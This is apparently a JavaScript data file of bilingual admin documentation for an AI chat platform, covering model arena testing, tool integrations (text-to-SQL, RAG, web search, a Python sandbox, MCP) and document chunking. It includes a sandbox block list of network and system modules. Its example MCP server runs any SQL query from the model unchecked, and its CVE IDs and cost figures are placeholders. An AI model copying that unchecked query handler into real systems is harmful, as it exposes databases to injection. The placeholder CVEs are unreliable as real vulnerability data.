							desc: 'Automated metrics (optional, bổ trợ human votes):\n\n- Response length (tokens)\n- Response time (latency)\n- Cost per response\n- Factual accuracy (nếu có ground truth)\n- Hallucination rate (check với fact database)\n\nLưu ý: Human evaluation vẫn quan trọng nhất!'
						},
						{
							name: 'User Feedback Comments',
							desc: 'Phân tích comments từ voters:\n\n"Model A better because: clear, concise, correct Vietnamese grammar"\n"Model B worse: verbose, hallucinated facts, poor formatting"\n\nExtract themes:\n- Clarity: 45 mentions (Model A wins)\n- Accuracy: 38 mentions (Model A wins)\n- Creativity: 22 mentions (Model B wins)\n\nQualitative insights rất giá trị!'
						},
						{
							name: 'Cost-Benefit Analysis',
							desc: 'Tổng hợp cost vs quality:\n\nModel A (gpt-4o):\n- Win rate: 62%\n- Cost: $5/1M input tokens\n- Avg response: 500 tokens = $0.0025/response\n\nModel B (llama3.1:70b Ollama):\n- Win rate: 38%\n- Cost: $0 (self-hosted)\n- Avg response: 500 tokens = $0/response\n\nROI analysis:\n- Quality improvement: +24% (gpt-4o better)\n- Cost increase: $0.0025/response\n- Break-even: Nếu 1 response tốt hơn = save 10 phút human time ($5/hr) = $0.83 value → gpt-4o worth it!\n\nKết luận: Dùng gpt-4o cho high-value tasks, Ollama cho bulk/low-stakes tasks.'
						}
					]
				},
				{
					title: '🎯 Arena Best Practices',
					items: [
						{
							name: 'Test Setup Recommendations',
							desc: '**Diverse prompts:**\nTest với 50-100 prompts đa dạng:\n- 30% common use cases (routine Q&A)\n- 30% edge cases (unusual questions)\n- 20% complex tasks (multi-step reasoning)\n- 20% domain-specific (industry jargon)\n\n**Blind testing:**\nLUÔN hide model names until after vote. Tránh bias:\n- "GPT-4o must be better" (brand bias)\n- "Expensive model must win" (price anchoring)\n\n**Representative voters:**\nRecruit voters match actual user base:\n- If B2B SaaS → test with sales, support, product teams\n- If consumer app → test with beta users\n- Avoid: Only developers testing (not representative)\n\n**Sufficient sample size:**\nMinimum votes per matchup:\n- Quick test: 20-30 votes\n- Confident decision: 50-100 votes\n- Publication-grade: 200+ votes\n\nStatistical significance: p-value < 0.05'
						},
						{
							name: 'Common Pitfalls to Avoid',
							desc: '❌ **Pitfall 1: Testing on easy prompts only**\nArena results: llama3.1 wins 55% vs gpt-4o\nReal usage: gpt-4o much better on complex tasks\nWhy: Test prompts too simple, both models nail them\n\nFix: Include hard prompts (multi-step reasoning, long context)\n\n❌ **Pitfall 2: Not segmenting by task type**\nOverall: gpt-4o wins 60%\nBut: claude better for creative (65%), gpt-4o better for code (75%)\n\nFix: Tag prompts by category, analyze separately\n\n❌ **Pitfall 3: Ignoring cost**\nModel A wins 55% but costs 10x more\nIs 5% improvement worth 10x cost? Often NO.\n\nFix: Always do cost-benefit analysis\n\n❌ **Pitfall 4: Small sample size**\n10 votes → gpt-4o wins 60%\nNot statistically significant! Could be random.\n\nFix: Get 50+ votes minimum\n\n❌ **Pitfall 5: Biased voter pool**\nOnly tech team votes → prefers technical accuracy\nReal users (sales, support) prefer friendly tone\n\nFix: Sample voters from all departments'
						}
					]
				},
				{
					title: '💡 Use Cases Chi Tiết',
					content: `**Use Case 1: Công ty chọn giữa GPT-4o ($$$) và Claude 3.5 Sonnet ($$)**

Arena setup:
- Duration: 14 days
- Prompts: 80 real customer queries from last month
- Voters: 15 customer support agents + 5 product managers
- Categories: Technical Q&A (40%), How-to (30%), Troubleshooting (30%)

Results:
Overall:
- gpt-4o: 52% wins
- claude-3.5-sonnet: 48% wins
- Ties: 10%

By category:
- Technical Q&A: gpt-4o 65%, claude 35%
- How-to: gpt-4o 45%, claude 55%
- Troubleshooting: gpt-4o 50%, claude 50%

Insights from comments:
- gpt-4o: "More accurate on technical details", "Better at citing docs"
- claude: "Friendlier tone", "Better at step-by-step instructions"

Cost-benefit:
- gpt-4o: $800/month (estimated)
- claude: $600/month (estimated)
- Quality diff: +4% overall (not significant)

Decision:
→ Use CLAUDE 3.5 Sonnet (better value for money, similar quality)
→ Route technical Q&A to gpt-4o (specialized use)

**Use Case 2: Open source vs Commercial (Budget challenge)**

Goal: Reduce API costs from $2K/month to <$500/month

Arena matchup:
- Model A: gpt-4o-mini (commercial, $0.15/1M)
- Model B: llama3.1:70b (Ollama local, free)

Test setup:
- 120 prompts (real user queries)
- 40 voters (all employees)
- 21 days

Results:
- gpt-4o-mini: 58% wins
- llama3.1:70b: 42% wins

By task:
- Simple Q&A: 50% vs 50% (tie!)
- Complex analysis: 75% vs 25% (gpt-4o-mini wins)
- Code generation: 60% vs 40% (gpt-4o-mini better)

Key insight: Llama3.1 AS GOOD for simple tasks (60% of workload!)

Decision:
→ Default model: llama3.1:70b Ollama (60% queries)
→ Fallback: gpt-4o-mini (40% complex queries)
→ Savings: $2K → $800/month (60% cost reduction)

**Use Case 3: Specialized domain (Legal contract review)**

Matchup:
- gpt-4o (general purpose)
- gpt-4o fine-tuned on legal contracts (custom model)

Test:
- 50 contract review prompts
- 10 lawyers as voters
- 30 days (slower, need domain experts)

Results:
- Fine-tuned: 72% wins
- Base gpt-4o: 28% wins

Comments:
- Fine-tuned: "Uses correct legal terminology", "Catches clauses I'd miss"
- Base: "Too general", "Misses domain-specific red flags"

Cost comparison:
- Fine-tuning cost: $5K one-time + $200/month hosting
- Better accuracy: Prevents 1 bad contract/month = $50K+ savings

ROI: 10000% (no-brainer!)

Decision:
→ Use fine-tuned model for all legal review
→ Keep training on new contracts (monthly fine-tuning)`
				}
			]
		},
		tools: {
			title: 'External Tools - Mở rộng khả năng AI',
			description: 'Tích hợp VannaAI, RAGFlow, MCP, Web Search, Code Execution để AI làm được nhiều hơn chat',
			sections: [
				{
					title: '🎯 Mục đích',
					content:
						'Cho phép AI sử dụng external tools để mở rộng khả năng vượt xa text generation:\n\n- Query databases (VannaAI Text-to-SQL)\n- Search documents (RAGFlow semantic search)\n- Browse web (Web Search với Google/DuckDuckGo)\n- Execute code (Python REPL)\n- Call APIs (MCP protocol)\n- Read/write files (Filesystem tools)\n- Trigger workflows (n8n, Zapier)\n\nTools transform AI from "answering questions" → "taking actions".'
				},
				{
					title: '🔧 Built-in Tools (Pre-configured)',
					items: [
						{
							name: 'VannaAI - Text-to-SQL',
							desc: 'Chuyển câu hỏi tiếng Việt/tiếng Anh thành SQL queries, execute trên Oracle/PostgreSQL/MySQL databases.\n\n**Use cases:**\n- "Có bao nhiêu nhân viên IT?" → SELECT COUNT(*) FROM EMPLOYEES WHERE DEPARTMENT=\'IT\'\n- "Top 5 sản phẩm bán chạy nhất tháng 10?" → SELECT PRODUCT_NAME, SUM(QUANTITY) FROM SALES WHERE MONTH=10 GROUP BY PRODUCT_NAME ORDER BY SUM DESC LIMIT 5\n- "Doanh thu quý 1 so với quý 1 năm ngoái?" → Complex SQL with YoY comparison\n\n**Setup:**\n1. Admin Settings → External Tools → VannaAI\n2. Configure database connection (host, port, credentials)\n3. Train VannaAI on your schema:\n   - Upload DDL (CREATE TABLE statements)\n   - Provide sample queries\n   - VannaAI learns table relationships\n4. Enable for users (permission control)\n\n**Security:**\n- Read-only database user (GRANT SELECT only)\n- Query timeout (max 30s)\n- Result limit (max 1000 rows)\n- No DROP/DELETE/UPDATE allowed\n- Audit log all queries\n\n**Best practices:**\n- Pre-train VannaAI với 50-100 sample queries\n- Use Vietnamese questions (VannaAI trained multilingual)\n- Review generated SQL before executing (trust but verify)\n- Cache frequent queries (avoid re-generating SQL)\n\n**Example workflow:**\nUser: "Lương trung bình phòng IT?"\n↓ VannaAI generates SQL\n↓ Show SQL to user for approval\n↓ Execute on Oracle\n↓ Format results in table\n↓ AI explains: "Lương trung bình phòng IT là 25M VNĐ (42 nhân viên)"'
						},
						{
							name: 'RAGFlow - Document Search',
							desc: 'Semantic search tài liệu nội bộ (PDF, DOCX, Excel, TXT, Markdown). AI tìm thông tin từ knowledge base thay vì hallucinate.\n\n**Use cases:**\n- "Chính sách nghỉ phép của công ty?" → Search HR policy docs\n- "Cách setup VPN?" → Search IT SOPs\n- "Contract template cho vendor?" → Search legal docs\n- "Meeting notes về Project X?" → Search meeting transcripts\n\n**Setup:**\n1. Upload documents:\n   - Admin Settings → Documents → RAGFlow\n   - Drag & drop files hoặc bulk upload\n   - Supported: PDF, DOCX, PPTX, XLSX, TXT, MD, HTML\n2. Configure chunking:\n   - Chunk size: 1000-1500 chars (balance accuracy vs context)\n   - Overlap: 200 chars (avoid missing info at boundaries)\n3. Choose embedding model:\n   - text-embedding-3-small: Fast, cheap ($0.02/1M tokens)\n   - text-embedding-3-large: Best quality ($0.13/1M tokens)\n   - nomic-embed-text: Free (Ollama local)\n4. Set permissions:\n   - Public: All users can search\n   - Private: Only document owner\n   - Team: Share with specific groups\n\n**How it works:**\n1. Documents → chunked → embedded → stored in vector DB (Qdrant)\n2. User query → embedded → similarity search (cosine similarity)\n3. Top 5 most relevant chunks retrieved\n4. AI generates answer based on retrieved context\n5. Cite sources (show which doc/page)\n\n**Best practices:**\n- Organize docs in collections (HR, IT, Legal, Sales)\n- Update docs regularly (RAG only as good as knowledge base)\n- Use metadata filters (search only recent docs, specific department)\n- Hybrid search: Semantic + keyword (catch exact terms)\n\n**Example:**\nUser: "Quy trình onboarding nhân viên mới?"\n↓ RAGFlow searches HR_Policies collection\n↓ Finds "Employee_Onboarding_2024.pdf" page 3-5\n↓ Retrieves relevant chunks\n↓ AI: "Quy trình onboarding gồm 5 bước:\n1. IT setup (Day 1)\n2. HR orientation (Day 1)\n3. Department intro (Day 2)\n4. Buddy assignment (Week 1)\n5. 30-day review (Month 1)\n\n📄 Source: Employee_Onboarding_2024.pdf, pages 3-5"'
						},
						{
							name: 'Web Search',
							desc: 'Tìm kiếm real-time information trên internet (Google, DuckDuckGo, SearXNG). AI có thể trả lời câu hỏi về current events, latest news, prices, weather.\n\n**Use cases:**\n- "Giá Bitcoin hôm nay?" → Search CoinMarketCap\n- "Latest AI news this week?" → Search Google News\n- "Weather in Hanoi tomorrow?" → Search weather APIs\n- "Python 3.12 new features?" → Search Python docs\n\n**Configuration:**\nAdmin Settings → Web Search:\n\n1. **Search Engine:**\n   - Google (best results, costs API key)\n   - DuckDuckGo (privacy-focused, free)\n   - SearXNG (self-hosted, free, privacy)\n   - Bing (Microsoft, API key required)\n\n2. **API Keys:**\n   - Google: Get from console.cloud.google.com (Custom Search API)\n   - SerpAPI: Alternative, easy setup\n   - Brave Search: Privacy-focused, paid\n\n3. **Search Settings:**\n   - Max results per query: 5-10 (balance speed vs coverage)\n   - Safe search: On (filter adult content)\n   - Region: vi-VN (Vietnamese results priority)\n   - Time filter: Past day/week/month/year/all\n\n4. **Rate Limits:**\n   - Max searches per user per day: 50 (prevent abuse)\n   - Cooldown: 3s between searches\n   - Cache results: 1 hour (avoid redundant searches)\n\n**How it works:**\n1. User asks question requiring web search\n2. AI decides: "I need current info, use web search tool"\n3. Generate search query (extract keywords from user question)\n4. Execute search → get top 10 results\n5. Scrape snippets/summaries\n6. AI synthesizes answer from multiple sources\n7. Cite URLs\n\n**Best practices:**\n- Combine with RAG: Search internal docs FIRST, web if not found\n- Use SearXNG (self-hosted) to avoid API costs + privacy\n- Cache popular queries (weather, stock prices refresh every hour)\n- Set quota limits (prevent $$$$ Google API bills)\n\n**Example:**\nUser: "VN stock market performance this week?"\n↓ AI: Need real-time data, use web search\n↓ Query: "vietnam stock market performance this week"\n↓ Search Google → top 10 results\n↓ Extract: "VN-Index +2.3%, HNX-Index +1.8% (5 days)"\n↓ AI: "Thị trường chứng khoán VN tuần này tăng:\n- VN-Index: +2.3% (lên 1,245 điểm)\n- HNX-Index: +1.8%\n- Top gainers: VCB (+5%), VNM (+3%)\n\n🔗 Sources:\n- vnexpress.net/kinh-doanh/...\n- cafef.vn/thi-truong/..."'
						},
						{
							name: 'Code Execution (Python REPL)',
							desc: 'Chạy Python code trong sandbox environment. AI có thể làm math, data analysis, plot charts, file processing.\n\n**Use cases:**\n- "Tính tổng dãy Fibonacci 100 số đầu" → Write Python code, execute\n- "Vẽ biểu đồ doanh thu 6 tháng" → matplotlib chart\n- "Phân tích file CSV này" → pandas analysis\n- "Convert JSON này sang Excel" → pandas to_excel()\n\n**Security (CRITICAL!):**\nCode execution = RCE risk. MUST sandbox:\n\n1. **Isolated environment:**\n   - Docker container per execution\n   - No network access (offline)\n   - Ephemeral (destroyed after 30s)\n   - Limited resources (1 CPU core, 512MB RAM)\n\n2. **Restricted imports:**\n   - Whitelist: numpy, pandas, matplotlib, scipy, scikit-learn\n   - Blacklist: os, subprocess, socket, requests, urllib\n   - Block: file I/O outside /tmp\n\n3. **Execution limits:**\n   - Timeout: 10 seconds max\n   - Output size: 1MB max\n   - No infinite loops (watchdog timer)\n\n4. **Permissions:**\n   - Admin only: ON by default\n   - Power users: After review\n   - Regular users: OFF (too risky)\n\n**Configuration:**\nAdmin Settings → Code Execution:\n- Enable Python: ON/OFF\n- Timeout: 5-30s\n- Max output: 100KB - 10MB\n- Allowed libraries: (whitelist)\n- Enable for roles: admin, power_user\n\n**Example:**\nUser: "Vẽ biểu đồ doanh thu 6 tháng: [10, 15, 13, 20, 25, 30] triệu"\n↓ AI generates code:\n```python\nimport matplotlib.pyplot as plt\nmonths = ["T1", "T2", "T3", "T4", "T5", "T6"]\nrevenue = [10, 15, 13, 20, 25, 30]\nplt.figure(figsize=(8, 5))\nplt.bar(months, revenue, color="blue")\nplt.xlabel("Tháng")\nplt.ylabel("Doanh thu (triệu VNĐ)")\nplt.title("Doanh thu 6 tháng")\nplt.savefig("/tmp/chart.png")\nprint("Chart saved!")\n```\n↓ Execute in sandbox\n↓ Return chart image\n↓ Display in chat\n\n⚠️ WARNING: Code execution is HIGH RISK. Only enable for trusted users. Review all code before running if possible.'
						}
					]
				},
				{
					title: '🔌 MCP (Model Context Protocol)',
					items: [
						{
							name: 'MCP Overview',
							desc: 'Model Context Protocol (MCP) là tiêu chuẩn mở để AI tools communicate với external services. Think "API cho AI agents".\n\n**MCP vs traditional APIs:**\n- Traditional API: Dev writes code to call API\n- MCP: AI agent tự động discover + call tools\n\n**MCP architecture:**\n1. MCP Server: Exposes tools (filesystem, database, GitHub, Slack)\n2. MCP Client: Open WebUI connects to MCP servers\n3. Tools: Functions AI can call (read_file, create_pr, send_message)\n\n**Official MCP servers:**\nhttps://github.com/modelcontextprotocol/servers\n\n- @modelcontextprotocol/server-filesystem: Read/write files\n- @modelcontextprotocol/server-github: GitHub API\n- @modelcontextprotocol/server-postgres: Database queries\n- @modelcontextprotocol/server-slack: Slack integration\n- @modelcontextprotocol/server-google-drive: Google Drive\n- Many more...\n\n**Example MCP tool:**\n```json\n{\n  "name": "read_file",\n  "description": "Read contents of a file",\n  "parameters": {\n    "path": { "type": "string", "description": "File path" }\n  }\n}\n```\n\nAI sees this → knows how to call read_file("/path/to/file.txt")'
						},
						{
							name: 'Setting up MCP Servers',
							desc: 'Admin Settings → External Tools → MCP:\n\n**Step 1: Install MCP server**\n```bash\n# Example: Filesystem MCP server\nnpm install -g @modelcontextprotocol/server-filesystem\n```\n\n**Step 2: Configure in Open WebUI**\nAdd MCP server config:\n```json\n{\n  "name": "filesystem",\n  "type": "mcp",\n  "url": "http://localhost:3000",\n  "api_key": "your-mcp-api-key",\n  "tools": [\n    "read_file",\n    "write_file",\n    "list_directory"\n  ]\n}\n```\n\n**Step 3: Test connection**\n- Open WebUI fetches tool definitions from MCP server\n- AI can now see available tools\n- User asks: "List files in /docs"\n- AI calls list_directory("/docs") via MCP\n- Results returned\n\n**Step 4: Set permissions**\n- Admin: All tools\n- Power users: Read-only tools (read_file, list_directory)\n- Regular users: No direct access (ask admin to enable)\n\n**Common MCP servers to setup:**\n1. Filesystem (read/write company files)\n2. GitHub (create PRs, issues)\n3. Slack (send messages, read channels)\n4. Postgres (query databases)\n5. Google Drive (access docs)\n6. n8n (trigger workflows)'
						},
						{
							name: 'Tool Permissions & Safety',
							desc: 'MCP tools có thể nguy hiểm (write_file, delete_file, execute_command). MUST control access:\n\n**Permission levels:**\n\n1. **Auto-approve (Dangerous!):**\n   - AI can call tool without asking user\n   - Use ONLY for safe tools (read_file, list_directory)\n   - Example: read_file() always safe\n\n2. **User confirmation required:**\n   - AI asks permission before calling\n   - Show tool call params to user\n   - User approves/rejects\n   - Example: write_file() needs approval\n\n3. **Admin approval:**\n   - User requests → admin reviews → approves\n   - For destructive actions (delete_file, drop_table)\n\n4. **Blocked:**\n   - Tool completely disabled for this user/role\n   - Example: Regular users cannot execute_command()\n\n**Best practice permission matrix:**\n\nRead-only tools (auto-approve OK):\n- read_file, list_directory, get_metadata\n- search_documents, query_database (SELECT only)\n- get_github_pr, list_slack_channels\n\nWrite tools (user confirmation):\n- write_file, create_directory\n- send_slack_message, create_github_issue\n- update_database (UPDATE/INSERT)\n\nDestructive tools (admin only):\n- delete_file, drop_table, execute_command\n- delete_github_repo, archive_slack_channel\n\n**Audit log:**\nLog ALL tool calls:\n- Who called\n- Which tool\n- Parameters\n- Timestamp\n- Result (success/failure)\n\nReview logs weekly for suspicious activity.'
						},
						{
							name: 'Building Custom MCP Tools',
							desc: 'Tạo MCP tool riêng cho company internal services:\n\n**Example: ERP integration tool**\n\nYour company có Oracle ERP, muốn AI query được:\n\n```javascript\n// erp-mcp-server.js\nimport { Server } from "@modelcontextprotocol/sdk/server/index.js";\nimport oracledb from "oracledb";\n\nconst server = new Server({\n  name: "erp-tools",\n  version: "1.0.0"\n});\n\nserver.setRequestHandler("tools/list", async () => {\n  return {\n    tools: [\n      {\n        name: "query_erp",\n        description: "Query Oracle ERP database",\n        inputSchema: {\n          type: "object",\n          properties: {\n            query: { type: "string", description: "SQL query" }\n          }\n        }\n      }\n    ]\n  };\n});\n\nserver.setRequestHandler("tools/call", async (request) => {\n  if (request.params.name === "query_erp") {\n    const connection = await oracledb.getConnection(config);\n    const result = await connection.execute(request.params.arguments.query);\n    return { result: result.rows };\n  }\n});\n\nserver.start({ port: 3000 });\n```\n\n**Deploy:**\n```bash\nnode erp-mcp-server.js\n```\n\n**Configure in Open WebUI:**\nAdd MCP server URL → AI can now query ERP!\n\nUser: "Số lượng PO tháng này?"\n↓ AI calls query_erp("SELECT COUNT(*) FROM PURCHASE_ORDERS WHERE MONTH=11")\n↓ Returns: 245 POs\n↓ AI: "Tháng này có 245 POs"\n\n**Security for custom MCP:**\n- Authentication: API key required\n- Authorization: Check user permissions\n- Input validation: Prevent SQL injection\n- Rate limiting: Max 100 calls/hour\n- Audit logging: Log all queries'
						}
					]
				},
				{
					title: '💡 Tool Orchestration Use Cases',
					content: `**Use Case 1: Smart document assistant (RAG + Web Search + Code)**

User: "So sánh doanh thu Q3 năm nay với Q3 năm ngoái, vẽ chart"

AI workflow:
1. Check internal docs (RAG):
   - Found: "Q3_2024_Revenue.xlsx" → 150M
   - Found: "Q3_2023_Revenue.xlsx" → 120M
2. Data retrieved, calculate growth:
   - Code execution: (150-120)/120*100 = 25% YoY growth
3. Plot chart (matplotlib):
   - Bar chart: Q3 2023 vs Q3 2024
4. Return:
   - "Doanh thu Q3 2024: 150M (+25% YoY)\n     Q3 2023: 120M\n     [Chart image]"

**Use Case 2: DevOps automation (MCP + Code + Web)**

User: "Latest security CVEs in our Node.js dependencies?"

AI workflow:
1. List files (filesystem MCP):
   - read_file("package.json") → extract dependencies
2. Web search:
   - Search "CVE 2024 express.js" → found CVE-2024-1234
   - Search "CVE 2024 mongoose" → found CVE-2024-5678
3. Code execution:
   - Parse package.json, match vulnerable versions
4. GitHub MCP:
   - create_github_issue("Security: Update express.js to fix CVE-2024-1234")
5. Return:
   - "Found 2 CVEs:\n     - express.js 4.17.1 → CVE-2024-1234 (HIGH)\n     - mongoose 6.0.0 → CVE-2024-5678 (MEDIUM)\n     \n     ✅ Created GitHub issues #123, #124\n     \n     Recommended: Update dependencies ASAP"

**Use Case 3: Customer support (RAG + VannaAI + Slack)**

User (support agent): "@AI Customer asks: How many licenses do we have left?"

AI workflow:
1. VannaAI query ERP:
   - "Licenses purchased - licenses used" → SQL query
   - Result: 250 purchased, 180 used, 70 available
2. RAG search:
   - Find "License_Policy.pdf" → max 300 licenses
3. Check threshold (code execution):
   - 70/250 = 28% remaining (below 30% threshold!)
4. Slack MCP:
   - send_message(channel="sales", text="⚠️ Only 70 licenses left, contact vendor for more")
5. Return to agent:
   - "Customer has 70 licenses available (out of 250 purchased).\n     \n     ⚠️ Alert sent to #sales: Running low on licenses."

Tools used: VannaAI (ERP query) + RAG (policy docs) + Code (math) + Slack (notification)

**Use Case 4: Research assistant (Web + RAG + Code + MCP)**

User (researcher): "Find latest papers on transformers, summarize, save to my notes"

AI workflow:
1. Web search (Google Scholar):
   - Query: "transformers architecture papers 2024"
   - Top 10 results retrieved
2. Scrape abstracts (web tool):
   - Extract key findings from each paper
3. RAG check:
   - Search internal research notes → found 2 related papers from last year
4. Code execution:
   - Deduplicate papers (hash abstracts)
   - Sort by citation count
5. Filesystem MCP:
   - write_file("research_notes/transformers_2024.md", summary)
6. Google Drive MCP:
   - Upload to shared drive
7. Return:
   - "Found 8 new papers on transformers (2024):\n     \n     1. 'Attention Is All You Still Need' (1234 citations)\n     2. 'Efficient Transformers Survey' (567 citations)\n     ...\n     \n     Summary saved to:\n     - Local: research_notes/transformers_2024.md\n     - Drive: Research/Transformers/2024_summary.md"`
				}
			]
		},
		documents: {
			title: 'Documents - RAG System',
			description: 'Upload, chunk, embed, và search documents để AI trả lời dựa trên knowledge base',
			sections: [
				{
					title: '🎯 Mục đích',
					content:
						'RAG (Retrieval-Augmented Generation) cho phép AI trả lời câu hỏi dựa trên tài liệu nội bộ thay vì chỉ training data. Upload company SOPs, policies, meeting notes, technical docs → AI becomes expert về business của bạn.\n\n**Tại sao cần RAG:**\n1. LLMs không biết về company data (chưa training)\n2. Fine-tuning đắt ($10K+) và khó update\n3. RAG: Upload docs → AI instantly có knowledge\n4. Cite sources (trích dẫn chính xác, không hallucinate)'
				},
				{
					title: '📤 Document Upload & Management',
					items: [
						{
							name: 'Supported File Formats',
							desc: 'Admin Settings → Documents → Upload:\n\n**Text documents:**\n- PDF: Scanned (OCR) và digital PDFs\n- DOCX, DOC: Microsoft Word\n- TXT: Plain text\n- MD: Markdown (GitHub READMEs, docs)\n- RTF: Rich text format\n\n**Spreadsheets:**\n- XLSX, XLS: Excel (converts tables to text)\n- CSV: Comma-separated values\n\n**Presentations:**\n- PPTX, PPT: PowerPoint (extracts text + notes)\n\n**Code:**\n- PY, JS, TS, JAVA, etc.: Source code files\n- JSON, YAML: Config files\n\n**Web:**\n- HTML: Web pages (strips HTML tags)\n- XML: Structured data\n\n**Other:**\n- EML, MSG: Email archives\n- EPUB: Ebooks\n\nMax file size: 50MB per file (configurable)\nBatch upload: Up to 100 files at once'
						},
						{
							name: 'Document Collections (Organization)',
							desc: 'Organize documents vào collections (folders) để quản lý:\n\n**Example collections:**\n1. **HR_Policies**\n   - Employee_Handbook.pdf\n   - Leave_Policy.docx\n   - Benefits_Guide.pdf\n   - Onboarding_Checklist.xlsx\n\n2. **IT_SOPs**\n   - VPN_Setup_Guide.md\n   - Laptop_Provisioning.docx\n   - Security_Policy.pdf\n   - Incident_Response_Plan.docx\n\n3. **Sales_Playbooks**\n   - Discovery_Questions.docx\n   - Objection_Handling.pdf\n   - Pricing_Guide.xlsx\n   - Case_Studies/ (subfolder)\n\n4. **Technical_Docs**\n   - API_Reference.md\n   - Architecture_Design.pdf\n   - Database_Schema.sql\n   - Deployment_Guide.docx\n\n**Benefits:**\n- Scoped search: Search only HR docs when HR question\n- Permissions: Sales team sees Sales docs only\n- Version control: Keep old versions in archive collection\n- Better relevance: Fewer irrelevant results'
						},
						{
							name: 'Document Metadata & Tagging',
							desc: 'Add metadata để improve search relevance:\n\n**Auto-extracted metadata:**\n- File name, type, size\n- Upload date, uploader\n- Last modified date\n- Page count (PDFs)\n- Word count\n- Language detected\n\n**Custom metadata (manual):**\n- Department: HR, IT, Sales, Legal\n- Document type: Policy, SOP, Guide, Report\n- Audience: All, Managers only, Admins only\n- Effective date: 2024-01-01\n- Expiry date: 2025-12-31 (auto-archive old docs)\n- Version: v1.2\n- Tags: "onboarding", "security", "benefits"\n- Confidentiality: Public, Internal, Confidential, Secret\n\n**Use metadata filters in search:**\nUser: "Latest HR policies from 2024"\n↓ Filter: department=HR, effective_date>=2024-01-01\n↓ Search within filtered docs only\n↓ More relevant results'
						},
						{
							name: 'Document Versioning',
							desc: 'Quản lý multiple versions của same document:\n\n**Example: Employee_Handbook.pdf**\n- v1.0 (2023-01-01): Original\n- v1.1 (2023-06-15): Updated leave policy\n- v2.0 (2024-01-01): Major revision\n\n**Versioning strategies:**\n\n1. **Keep all versions:**\n   - Good: Full history, can reference old policies\n   - Bad: Search clutter (which version is current?)\n\n2. **Keep latest + archive old:**\n   - Default search: Latest version only\n   - Archive collection: All old versions\n   - Best balance\n\n3. **Replace old versions:**\n   - Only latest exists\n   - Save storage space\n   - Lose history (not recommended for compliance)\n\n**Version control features:**\n- Auto-detect duplicates (same filename)\n- Prompt: "Replace v1.1 or keep both?"\n- Track changes: Who updated, when, what changed\n- Rollback: Restore old version if needed'
						}
					]
				},
				{
					title: '🧩 Text Chunking & Processing',
					items: [
						{
							name: 'Chunk Size (Critical Parameter)',
							desc: 'Chia documents thành chunks (đoạn văn bản nhỏ) để embedding và search. Chunk size = tradeoff:\n\n**Small chunks (200-500 chars):**\n✅ Pros:\n- Very precise search (find exact sentence)\n- Low false positives\n- Fast embedding\n\n❌ Cons:\n- Lose context (1 sentence alone may be unclear)\n- More chunks = more search results to rank\n- May miss broader context\n\n**Medium chunks (1000-1500 chars) - RECOMMENDED:**\n✅ Pros:\n- Good balance precision vs context\n- 1-2 paragraphs per chunk (readable)\n- Works well for most use cases\n\n❌ Cons:\n- Slightly less precise than small chunks\n\n**Large chunks (2000-4000 chars):**\n✅ Pros:\n- Full context (entire section)\n- Fewer chunks to manage\n\n❌ Cons:\n- Less precise (return whole page for 1-sentence answer)\n- Slower embedding\n- May exceed LLM context window\n\n**Recommendations by doc type:**\n- Technical docs (APIs, code): 500-800 (need precision)\n- Policies, SOPs: 1000-1500 (standard)\n- Long-form content (books): 2000-3000 (need context)\n- FAQs: 200-400 (each Q&A is self-contained)\n\n**Example:**\nChunk size = 1000\nDocument: 5000 chars\n→ 5 chunks created\n→ User searches → finds chunk #3 (most relevant)\n→ Return chunk #3 to AI for answer generation'
						},
						{
							name: 'Chunk Overlap (Critical!)',
							desc: 'Số ký tự overlap giữa chunks liên tiếp. Prevent mất thông tin ở ranh giới chunks.\n\n**Problem without overlap:**\nChunk 1: "...important information about X"\nChunk 2: "can be found in section Y..."\n\n→ Chunk boundary cuts sentence in half!\n→ Both chunks incomplete, search fails\n\n**Solution: Overlap**\nChunk 1: "...important information about X can be found in section Y..." (chars 0-1000)\nChunk 2: "...information about X can be found in section Y and also..." (chars 800-1800)\n\n→ Overlap = 200 chars\n→ Full sentence appears in both chunks\n→ Search succeeds\n\n**Overlap recommendations:**\n- Chunk size 500: Overlap 100 (20%)\n- Chunk size 1000: Overlap 200 (20%)\n- Chunk size 2000: Overlap 300-400 (15-20%)\n\n**Too little overlap (<10%):**\n- Risk missing info at boundaries\n- Especially bad for technical docs (split code examples)\n\n**Too much overlap (>30%):**\n- Redundant chunks\n- Slower embedding\n- Waste storage\n\n**Best practice: 15-25% overlap**'
						},
						{
							name: 'Smart Chunking (Advanced)',
							desc: 'Thay vì split theo character count, split theo semantic boundaries:\n\n**Character-based chunking (basic):**\n```\n"...end of paragraph. Next paragraph starts..." → split here (even mid-sentence!)\n```\n\n**Smart chunking (better):**\nRespect:\n1. **Paragraph boundaries** (\\n\\n)\n   - Don\'t split paragraphs\n2. **Section headers** (## Header)\n   - New chunk at each section\n3. **Lists** (-, *, 1.)\n   - Keep list items together\n4. **Code blocks** (```code```)\n   - Never split code\n5. **Tables**\n   - Keep table intact\n\n**Algorithm:**\n```\nWhile document has remaining text:\n  1. Try to chunk by section (if header exists)\n  2. Else chunk by paragraph (if \\n\\n)\n  3. Else chunk by sentence (if . or ! or ?)\n  4. Else chunk by character (fallback)\n```\n\n**Result:**\nCleaner chunks → better search → better answers\n\n**Configuration:**\nAdmin Settings → Documents → Chunking:\n- Strategy: smart | character | sentence | paragraph\n- Chunk size: 1000-1500\n- Overlap: 200-300\n- Respect boundaries: ON'
						},
						{
							name: 'Document Preprocessing',
							desc: 'Clean documents trước khi chunking:\n\n**Steps:**\n\n1. **Text extraction:**\n   - PDFs → extract text (pdfminer, PyPDF2)\n   - DOCX → extract paragraphs (python-docx)\n   - Images → OCR (Tesseract) if scanned PDF\n\n2. **Cleaning:**\n   - Remove headers/footers (page numbers, "Confidential")\n   - Remove excessive whitespace (\\n\\n\\n → \\n)\n   - Fix encoding issues (UTF-8 normalization)\n   - Remove special chars (​, ⁠, etc.)\n\n3. **Structure normalization:**\n   - Convert tables → markdown tables\n   - Convert lists → bullet points\n   - Convert bold/italic → markdown (**text**, *text*)\n\n4. **Language detection:**\n   - Detect primary language (langdetect)\n   - Flag multilingual docs (Vietnamese + English mix)\n\n5. **De-duplication:**\n   - Hash each chunk (MD5)\n   - Skip duplicate chunks (same content in multiple docs)\n   - Save storage + improve relevance\n\n**Quality checks:**\n- Min chunk size: 50 chars (discard too short chunks)\n- Max chunk size: 4000 chars (split long chunks)\n- Readability: Flag chunks with high special char ratio\n\n**Logging:**\nLog preprocessing issues:\n- "Page 5 of contract.pdf: OCR failed"\n- "Sheet2 of budget.xlsx: No text extracted"\n- "Document too large (100MB), skipped"'
						}
					]
				},
				{
					title: '🔢 Embedding Models',
					items: [
						{
							name: 'Embedding Model Selection',
